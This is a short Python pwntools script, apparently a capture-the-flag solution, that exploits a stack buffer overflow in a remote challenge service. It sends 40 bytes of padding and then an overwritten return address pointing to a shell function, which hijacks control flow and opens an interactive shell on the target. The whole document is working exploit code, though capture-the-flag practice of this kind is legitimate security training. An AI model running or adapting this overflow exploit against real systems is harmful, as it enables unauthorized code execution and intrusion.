from pwn import *
context.arch = 'amd64'
p = remote('node4.anna.nssctf.cn','27791')
_shall = 0x40072C
# 8 + 32
payload = flat(b'a' * 40, p64(_shall))

p.sendline(payload)
p.interactive()